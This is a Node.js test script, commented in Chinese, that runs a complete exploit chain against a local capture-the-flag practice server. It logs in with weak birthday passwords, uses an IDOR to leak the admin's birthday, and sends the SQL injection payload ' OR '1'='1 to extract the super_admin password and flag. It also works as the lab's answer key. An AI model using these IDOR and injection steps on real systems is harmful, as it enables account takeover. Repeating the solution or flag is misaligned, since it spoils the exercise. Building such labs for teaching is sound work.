// 自測：對執行中的靶機跑完整條攻擊鏈，每一關都 assert。
// 用法：node test-chain.mjs  （預設打 http://localhost:8080，可用 BASE 覆蓋）
import assert from 'node:assert/strict';

const BASE = process.env.BASE || 'http://localhost:8080';
const FLAG = process.env.FLAG || 'FLAG{sup3r_adm1n_1218_pwn3d}';

// 不自動跟隨轉址，並從回應抓 set-cookie 當成登入後的 session
async function req(path, { cookie, method = 'GET', body } = {}) {
  const res = await fetch(BASE + path, {
    method, redirect: 'manual',
    headers: { ...(cookie ? { cookie } : {}), ...(body ? { 'content-type': 'application/x-www-form-urlencoded' } : {}) },
    body,
  });
  const text = res.status >= 300 && res.status < 400 ? '' : await res.text();
  return { status: res.status, text, cookie: (res.headers.get('set-cookie') || '').split(';')[0] };
}

async function login(username, password) {
  const r = await req('/login', { method: 'POST', body: new URLSearchParams({ username, password }).toString() });
  assert.equal(r.status, 302, `${username} 應登入成功`);
  assert.match(r.cookie, /^sid=/, `${username} 應拿到 session`);
  return r.cookie;
}

let pass = 0;
const ok = (msg) => { console.log('  ✓', msg); pass++; };

// 關 0：未登入被擋
assert.equal((await req('/drive')).status, 302, '/drive 未登入應轉回登入頁');
assert.equal((await req('/admin')).status, 302, '/admin 未登入應轉回登入頁');
ok('未登入無法進入任何內頁');

// 關 2：用起始帳號（名字+生日）登入
const ming = await login('xiaoming', '20050312');
ok('一般使用者可用 名字+生日 登入');

// 關 3-4：IDOR，改 id 看到 admin 的生日
const p1 = await req('/profile?id=1', { cookie: ming });
assert.match(p1.text, /小明/, '看自己的個人資料正常');
const padmin = await req('/profile?id=5', { cookie: ming });
assert.match(padmin.text, /管理員/, 'IDOR 應看到 admin 的個人資料');
const adminBirthday = padmin.text.match(/<td>(\d{8})<\/td>/)?.[1];
assert.equal(adminBirthday, '19880815', 'IDOR 應洩漏 admin 的生日');
ok('IDOR：改 id 看到 admin 的生日 ' + adminBirthday);

// 一般使用者不能用管理工具
assert.equal((await req('/admin', { cookie: ming })).status, 403, '一般使用者進 /admin 應 403');
ok('一般使用者無法使用管理工具（403）');

// 關 5：用 IDOR 拿到的生日登入 admin
const admin = await login('admin', adminBirthday);
assert.equal((await req('/admin', { cookie: admin })).status, 200, 'admin 可進管理工具');
ok('用洩漏的生日登入 admin');

// 關 6：正常搜尋撈不到 super_admin
const normal = await req('/admin?q=' + encodeURIComponent('super'), { cookie: admin });
assert.doesNotMatch(normal.text, /super_admin/, '正常搜尋不該看到 super_admin');
ok('正常搜尋看不到 super_admin（被預設過濾擋住）');

// 關 7：SQL Injection 繞過過濾，撈出 super_admin 的密碼
const inj = await req('/admin?q=' + encodeURIComponent("' OR '1'='1"), { cookie: admin });
assert.match(inj.text, /super_admin/, "SQLi 應撈出 super_admin");
// 鎖定 super_admin 那一列（帳號欄 = super_admin），再取同列的密碼 <code>
const superPw = inj.text.match(/<td>super_admin<\/td>[\s\S]*?<code>([^<]+)<\/code>/)?.[1];
assert.ok(superPw && superPw !== '19800101', 'SQLi 應露出 super_admin 的真密碼（不是生日）');
ok("SQLi：' OR '1'='1 撈出 super_admin 密碼 " + superPw);

// 關 8：登入 super_admin 拿 flag
const su = await login('super_admin', superPw);
const flagPage = await req('/drive', { cookie: su });
assert.match(flagPage.text, new RegExp(FLAG.replace(/[{}]/g, '\\$&')), 'super_admin 頁應顯示 flag');
ok('登入 super_admin 看到 flag');

console.log(`\n全部通過（${pass} 關）。flag = ${FLAG}`);
